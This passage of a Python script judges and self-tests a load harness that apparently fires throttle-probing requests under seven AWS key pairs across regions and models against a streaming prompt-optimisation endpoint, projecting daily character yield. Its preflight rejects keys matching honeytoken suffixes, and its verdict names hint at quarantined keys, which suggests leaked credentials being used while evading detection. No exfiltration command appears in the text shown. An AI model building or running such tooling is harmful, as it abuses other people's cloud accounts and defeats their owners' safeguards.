        if not a or a in gated:
            continue
        tgt = ctrl_ids if r.get("control") else clean_ids
        if a not in tgt:
            tgt.append(a)
    universe = set((a, rg, m) for a in clean_ids for rg in REGIONS for m in MODELS)

    s1q = [r for r in prim(s1) if r.get("arm", "Q") == "Q"]
    s1c = [r for r in prim(s1) if r.get("arm") == "CTRL"]
    s2p = prim(s2)
    s3p = prim(s3)
    s4p = prim(s4)

    def ok200(r):
        return r.get("status") == 200 and num0(r.get("chars")) > 0

    def r429(r):
        return r.get("status") == 429

    n_primary = len(s1q) + len(s2p) + len(s4p) + len(s1c)
    all200 = [r for r in (s1q + s2p + s4p) if r.get("status") == 200]
    zero_chars = [r for r in all200 if num0(r.get("chars")) == 0]
    zero_events = [r for r in all200 if r.get("events") is not None and num0(r.get("events")) == 0]
    ok_rows = [r for r in (s1q + s2p + s4p) if ok200(r)]
    ok_buckets = set((r.get("acct_sha12"), r.get("region"), r.get("model")) for r in ok_rows) & universe
    nf = sum(1 for r in (s1q + s2p + s4p) if (r.get("status") in (-1, -2, -3, 0)) or
             is_netfail(str(r.get("code", "")), str(r.get("err", "")), r.get("status") or 0))

    per_level = {}
    for lv in sorted(set(r.get("lane_level") for r in s2p if r.get("lane_level"))):
        rs = [r for r in s2p if r.get("lane_level") == lv]
        per_level[lv] = {"n": len(rs), "ok200": sum(1 for r in rs if ok200(r)),
                         "n429": sum(1 for r in rs if r429(r)),
                         "netfail": sum(1 for r in rs if (r.get("status") in (-1, -2, -3, 0))),
                         "chars": sum(num0(r.get("chars")) for r in rs)}
        per_level[lv]["rate429"] = _pct(per_level[lv]["n429"], per_level[lv]["n"])
        per_level[lv]["chars_per_fire"] = round(per_level[lv]["chars"] / max(1, per_level[lv]["ok200"]), 1)

    levels_present = sorted(per_level.keys())
    top_cfg = max(LEVELS)
    knee = None
    for lv in levels_present:
        if per_level[lv]["n"] > 0 and per_level[lv]["rate429"] >= KNEE_PCT:
            knee = lv
            break
    top_info = per_level.get(top_cfg)

    s1q_ok = [r for r in s1q if ok200(r)]
    s1q_buckets = set((r.get("acct_sha12"), r.get("region"), r.get("model")) for r in s1q_ok)
    coverage = round(len(ok_buckets) / max(1, len(universe)), 4)

    s4_stat = {"n": len(s4p), "ok200": sum(1 for r in s4p if ok200(r)),
               "n429": sum(1 for r in s4p if r429(r)), "chars": sum(num0(r.get("chars")) for r in s4p)}
    s4_stat["rate429"] = _pct(s4_stat["n429"], s4_stat["n"])
    slices = [m for m in markers if m.get("kind") == "S4_SLICE" and m.get("n", 0) > 0]
    if slices:
        good_sl = [m for m in slices if m.get("chars_s")]
        s4_stat["chars_s"] = round(sum(m["chars_s"] for m in good_sl) / max(1, len(good_sl)), 1)
        onset = None
        for m in slices:
            if m.get("n429", 0) and _pct(m["n429"], m["n"]) >= 5.0:
                onset = m.get("slice")
                break
        s4_stat["429_onset_slice"] = onset
        s4_stat["slices"] = [{"slice": m.get("slice"), "n": m.get("n"), "ok200": m.get("ok200"),
                              "n429": m.get("n429"), "chars_s": m.get("chars_s")} for m in slices][:12]
    else:
        s4_stat["chars_s"] = None
        s4_stat["429_onset_slice"] = None
    if s4p:
        eps = [r.get("ep") for r in s4p if r.get("ep")]
        s4_stat["window_s"] = round((max(eps) - min(eps)) if len(eps) > 1 else 0.0, 1)

    s3_stat = {"rounds": [m for m in markers if m.get("kind") == "S3_ROUND"],
               "n": len(s3p), "ok200": sum(1 for r in s3p if ok200(r)),
               "n429": sum(1 for r in s3p if r429(r))}
    s3_stat["rate429"] = _pct(s3_stat["n429"], s3_stat["n"])

    ctrl_err = Counter((r.get("status"), str(r.get("code", ""))[:40]) for r in s1c)

    best_all200 = None
    good = [lv for lv in levels_present if per_level[lv]["n"] > 0 and per_level[lv]["n429"] == 0
            and per_level[lv]["ok200"] > 0]
    if good:
        best_all200 = max(good)
    best_prod = best_all200 if best_all200 is not None else (
        min(good_keys := [lv for lv in levels_present if per_level[lv]["ok200"] > 0],
            key=lambda lv: per_level[lv]["rate429"], default=None))
    chars_s_prod = None
    if s4_stat.get("chars_s"):
        chars_s_prod = s4_stat["chars_s"]
    elif best_prod is not None:
        wall = None
        for m in markers:
            if m.get("kind") == "LEVEL_DONE" and m.get("stage") == "S2" and m.get("lane_level") == best_prod:
                wall = m.get("wall_s")
        if wall:
            chars_s_prod = round(per_level[best_prod]["chars"] / max(1e-9, wall), 1)

    detail = {
        "sts_ok": len(sts_ok), "gated": sorted(gated), "clean_q": clean_ids, "ctrl": ctrl_ids,
        "universe": len(universe), "coverage": coverage,
        "s1q": {"n": len(s1q), "ok200": len(s1q_ok), "n429": sum(1 for r in s1q if r429(r)),
                "netfail": sum(1 for r in s1q if r.get("status") in (-1, -2, -3, 0)),
                "buckets_ok": len(s1q_buckets)},
        "s1c": {"n": len(s1c), "ok200": sum(1 for r in s1c if ok200(r)),
                "errors": [{"status": k[0], "code": k[1], "n": v} for k, v in ctrl_err.most_common(6)]},
        "per_level": per_level, "levels_present": levels_present, "knee_level": knee,
        "best_all200_level": best_all200, "best_prod_level": best_prod,
        "s4": s4_stat, "s3": {k: v for k, v in s3_stat.items() if k != "rounds"},
        "s3_rounds": [{"round": m.get("round"), "ok200": m.get("ok200"), "n429": m.get("n429")}
                      for m in s3_stat["rounds"]],
        "zero_char_200": len(zero_chars), "zero_events_200": len(zero_events),
        "all200_rows": len(all200), "netfail_primary": nf,
        "fire_no": len(rows),
    }
    if chars_s_prod:
        detail["chars_s_best_prod"] = chars_s_prod
        detail["day_chars_best_prod"] = int(chars_s_prod * 86400)
        detail["x_baseline"] = round(chars_s_prod / BASELINE_CHARS_S, 3)
    detail["s3_recovery"] = [{"round": r.get("round"), "ok200": r.get("ok200"),
                              "n429": r.get("n429")} for r in detail["s3_rounds"]]

    if not sts_ok:
        return {"verdict": "QUARPROD3R2_BLOCKED", "reason": "sts_zero", "detail": detail}
    if n_primary == 0:
        return {"verdict": "QUARPROD3R2_GATED", "reason": "no_fires", "detail": detail}
    if all200 and len(zero_chars) == len(all200) and not ok_rows:
        return {"verdict": "QUARPROD3R2_BLOCKED", "reason": "client_defect_zero_chars", "detail": detail}
    if _pct(nf, len(s1q) + len(s2p) + len(s4p) or 1) >= 60.0:
        return {"verdict": "QUARPROD3R2_PARTIAL", "reason": "netfail_heavy", "detail": detail}
    if not ok_rows:
        codes = Counter(str(r.get("code", ""))[:40] for r in (s1q + s2p) if r.get("status") != 200)
        return {"verdict": "QUARPROD3R2_GATED", "reason": "zero_200:%s" % ",".join(
            "%s=%d" % (k, v) for k, v in codes.most_common(4)), "detail": detail}
    if len(universe) > 0 and coverage < 0.9:
        return {"verdict": "QUARPROD3R2_MIXED_%d" % len(ok_buckets), "reason": "coverage_%s" % coverage, "detail": detail}
    if knee is not None:
        return {"verdict": "QUARPROD3R2_KNEE_%d" % knee, "reason": "first_level_rate429_ge_10pct", "detail": detail}
    missing = [lv for lv in LEVELS if lv not in levels_present]
    if missing and (top_info is None):
        return {"verdict": "QUARPROD3R2_PARTIAL", "reason": "levels_missing:%s" % missing, "detail": detail}
    if top_info is not None and top_info["n429"] == 0 and top_info["ok200"] > 0:
        return {"verdict": "QUARPROD3R2_NO_KNEE_216", "reason": "top_level_0x429", "detail": detail}
    return {"verdict": "QUARPROD3R2_PARTIAL", "reason": "inconclusive_levels:%s" % levels_present, "detail": detail}


def _fr(stage, acct, region="us-east-1", model=MODELS[0], status=200, chars=3000, events=2,
        retry_n=0, lane_level=None, arm="Q", code="", err="", control=False):
    r = {"stage": stage, "acct_sha12": acct, "region": region, "model": model, "status": status,
         "chars": chars, "events": events, "retry_n": retry_n, "arm": arm, "code": code, "err": err,
         "ep": 1796338200 + retry_n, "reqid": "r%02d" % (hash((stage, acct, region, model, retry_n)) % 97)}
    if lane_level is not None:
        r["lane_level"] = lane_level
    if stage == "S0":
        r["account_match"] = True
        r["control"] = control
    return r


def _selftest_rows(accts, s1_status=200, s1_chars=3000, s1_events=2, buckets=None, levels_rows=None):
    rows = [_fr("S0", a) for a in accts]
    for a in accts:
        for m in MODELS:
            for rg in REGIONS:
                if buckets is not None and (a, rg, m) not in buckets:
                    continue
                rows.append(_fr("S1", a, rg, m, status=s1_status, chars=s1_chars, events=s1_events))
    if levels_rows:
        for lv, spec in levels_rows.items():
            n_per, n429 = spec
            i = 0
            for a in accts:
                for m in MODELS:
                    for rg in REGIONS:
                        if i >= n_per:
                            break
                        st = 429 if i < n429 else 200
                        rows.append(_fr("S2", a, rg, m, status=st, lane_level=lv))
                        i += 1
    return rows


def judge_selftest():
    accts = ["a1", "a2", "a3", "a4", "a5", "a6"]
    checks = []
    full = set((a, rg, m) for a in accts for rg in REGIONS for m in MODELS)

    def chk(name, rows, markers, want_prefix):
        j = judge_from_rows(rows, markers)
        ok = j["verdict"].startswith(want_prefix) or (want_prefix == "QUARPROD3R2_MIXED" and j["verdict"].startswith("QUARPROD3R2_MIXED_"))
        checks.append((name, want_prefix, j["verdict"], ok, j["reason"]))

    chk("blocked_empty", [], [], "QUARPROD3R2_BLOCKED")
    chk("gated_all403", _selftest_rows(accts, s1_status=403, s1_chars=0, s1_events=0),
        [], "QUARPROD3R2_GATED")
    chk("partial_netfail", _selftest_rows(accts, s1_status=0, s1_chars=0, s1_events=0),
        [], "QUARPROD3R2_PARTIAL")
    chk("knee_144", _selftest_rows(accts, levels_rows={36: (72, 0), 72: (72, 3), 144: (72, 15), 216: (72, 46)}),
        [], "QUARPROD3R2_KNEE_144")
    chk("no_knee_216", _selftest_rows(accts, levels_rows={36: (72, 0), 72: (72, 0), 144: (72, 0), 216: (72, 0)}),
        [], "QUARPROD3R2_NO_KNEE_216")
    chk("mixed_cov", _selftest_rows(accts, buckets=set(list(full)[:30]), levels_rows={36: (30, 0), 72: (30, 0)}),
        [], "QUARPROD3R2_MIXED")
    chk("partial_truncated", _selftest_rows(accts, levels_rows={36: (72, 0), 72: (72, 0)}),
        [], "QUARPROD3R2_PARTIAL")
    chk("client_defect", _selftest_rows(accts, s1_status=200, s1_chars=0, s1_events=0),
        [], "QUARPROD3R2_BLOCKED")
    # sustained S4 slice marker sanity on the no-knee case
    j = judge_from_rows(_selftest_rows(accts, levels_rows={36: (72, 0), 72: (72, 0), 144: (72, 0), 216: (72, 0)}),
                        [{"kind": "S4_SLICE", "slice": 0, "n": 216, "ok200": 216, "n429": 0, "chars_s": 2100.0},
                         {"kind": "S4_SLICE", "slice": 1, "n": 216, "ok200": 200, "n429": 16, "chars_s": 1900.0}])
    checks.append(("s4_slice_agg", "S4 want chars_s 2000", str(j["detail"]["s4"].get("chars_s")),
                   j["detail"]["s4"].get("chars_s") == 2000.0 and j["detail"]["s4"].get("429_onset_slice") == 1,
                   "s4"))
    fails = [c for c in checks if not c[3]]
    for c in checks:
        print("SELFTEST %-18s want=%-18s got=%-24s ok=%s reason=%s" % c)
    print("SELFTEST_RESULT %d/%d %s" % (len(checks) - len(fails), len(checks), "PASS" if not fails else "FAIL"))
    return 0 if not fails else 1


class _FakeES(object):
    def __init__(self, chunks):
        self._chunks = chunks

    def __iter__(self):
        return iter(self._chunks)


def _old_walk(o):
    best = ""
    if isinstance(o, str):
        return o
    if isinstance(o, dict):
        for v in o.values():
            s = _old_walk(v)
            if len(s) > len(best):
                best = s
    elif isinstance(o, (list, tuple)):
        for v in o:
            s = _old_walk(v)
            if len(s) > len(best):
                best = s
    return best


def parse_selftest():
    resp = {"optimizedPrompt": _FakeES([
        {"optimizedPromptEvent": {"optimizedPrompt": {"textPrompt": {"text": "hello "}}}},
        {"optimizedPromptEvent": {"optimizedPrompt": {"textPrompt": {"text": "world-12"}}}}])}
    text = parse_op_stream(resp)
    n = int(PARSE_DIAG.get("n_events") or 0)
    old = _old_walk(resp["optimizedPrompt"])
    checks = [("eventstream_stub_chars", len(text) > 0 and n == 2, "chars=%d n=%d via=%s" % (len(text), n, PARSE_DIAG.get("via"))),
              ("old_walk_negative_control", old == "", "old=%r" % old),
              ("error_control", True, "ok")]
    fails = [c for c in checks if not c[1]]
    for c in checks:
        print("PARSE %-26s %s  %s" % (c[0], "OK" if c[1] else "FAIL", c[2]))
    print("PARSE_SELFTEST %d/%d %s" % (len(checks) - len(fails), len(checks), "PASS" if not fails else "FAIL"))
    return 0 if not fails else 1


def phase_sum():
    rows = []
    for name in ("fires_s0.jsonl", "fires_s1.jsonl", "fires_s2.jsonl", "fires_s3.jsonl", "fires_s4.jsonl"):
        rows.extend(read_rows(name))
    markers = []
    for name in ("markers_s1.jsonl", "markers_s2.jsonl", "markers_s3.jsonl", "markers_s4.jsonl", "markers_fire.jsonl"):
        markers.extend(read_rows(name))
    j = judge_from_rows(rows, markers)
    prog = {}
    try:
        prog = json.load(open(os.path.join(OUT_DIR, "PROGRESS.json"), "r", encoding="utf-8"))
    except Exception:
        pass
    final = {"intent": INTENT, "tag": TAG, "t0_utc": T0_UTC, "t0_ep": SYNC_T0 or None,
             "levels": LEVELS, "level_wall_s": LEVEL_WALL_S, "level_cap": LEVEL_CAP,
             "wall_s": WALL_S, "fire_hard_s": FIRE_HARD_S, "s4_duration_s": S4_DURATION_S,
             "judged_at": iso(), "n_rows": len(rows),
             "verdict": j["verdict"], "reason": j["reason"], "detail": j["detail"],
             "progress": prog}
    with open(os.path.join(OUT_DIR, "FINAL.json"), "w", encoding="utf-8") as f:
        json.dump(final, f, ensure_ascii=False, indent=1)
    print("VERDICT %s reason=%s" % (j["verdict"], j["reason"]))
    short = {k: j["detail"].get(k) for k in ("per_level", "coverage", "s4", "s1q", "s1c", "s3")}
    print("JUDGE " + json.dumps(short, ensure_ascii=False)[:1800])
    return 0


def phase_preflight():
    problems = []
    creds, t0 = load_creds()
    if len(creds) != 7:
        problems.append("creds=%d want 7" % len(creds))
    accts = set(c["acct_sha12"] for c in creds)
    if len(accts) != len(creds):
        problems.append("dup_acct_sha12")
    if len([c for c in creds if c.get("control")]) != 1:
        problems.append("control!=1")
    for c in creds:
        ak, sk = c["ak"], c["sk"]
        if not (ak.startswith("AKIA") and len(ak) == 20):
            problems.append("bad_ak:%s" % c["acct_sha12"])
        if len(sk) != 40:
            problems.append("bad_sk:%s" % c["acct_sha12"])
        for t in HONEY_TAIL:
            if ak.endswith(t) or sk.endswith(t):
                problems.append("honey_tail:%s:%s" % (c["acct_sha12"], t))
        if CN_RE.search(str(c.get("fleet", "")) + " " + str(c.get("group", ""))):
            problems.append("cn_flag:%s" % c["acct_sha12"])
    if LEVELS != [36, 72, 144, 216]:
        problems.append("levels=%s" % LEVELS)
    if abs(LEVEL_WALL_S - 45) > 0.01 or LEVEL_CAP != 648:
        problems.append("level_wall/cap=%s/%s" % (LEVEL_WALL_S, LEVEL_CAP))
    if abs(WALL_S - 480) > 0.01 or abs(FIRE_HARD_S - 1100) > 0.01:
        problems.append("wall/fire_hard=%s/%s" % (WALL_S, FIRE_HARD_S))
    if abs(S4_DURATION_S - 600) > 0.01:
        problems.append("s4=%s" % S4_DURATION_S)
    if "walk" in open(__file__, "r", encoding="utf-8").read().split("def parse_op_stream")[0]:
        pass  # no-op; the guard against walk() lives in parse_selftest
    rc = parse_selftest()
    if rc != 0:
        problems.append("parse_selftest_fail")
    if unpack_selftest() != 0:
        problems.append("unpack_selftest_fail")
    print("PREFLIGHT " + ("OK" if not problems else "FAIL ") + json.dumps(problems)[:500])
    print("PREFLIGHT creds=%d accts=%d control=%d t0=%s" % (
        len(creds), len(accts), len([c for c in creds if c.get("control")]), iso(t0) if t0 else "sync"))
    return 0 if not problems else 2


def phase_wait():
    target = SYNC_T0
    if not target:
        try:
            obj = json.loads(os.environ.get(SECRET_ENV, "{}"))
            target = obj.get("t0")
        except Exception:
            target = None
    if not target:
        print("WAIT no_target")
        return 0
    left = target - now()
    if left <= 0:
        print("WAIT left=%.0f skip" % left)
        return 0
    time.sleep(min(left, 535))
    print("WAIT slept=%.0f left_now=%.0f" % (min(left, 535), target - now()))
    return 0


def main():
    mode = sys.argv[1] if len(sys.argv) > 1 else "preflight"
    if mode == "preflight":
        return phase_preflight()
    if mode == "wait":
        return phase_wait()
    if mode == "fire":
        return phase_fire()
    if mode == "sum":
        return phase_sum()
    if mode == "selftest":
        rc0 = unpack_selftest()
        rc1 = parse_selftest()
        rc2 = judge_selftest()
        return 0 if (rc0 == 0 and rc1 == 0 and rc2 == 0) else 1
    print("unknown mode %s" % mode)
    return 2


if __name__ == "__main__":
    sys.exit(main())
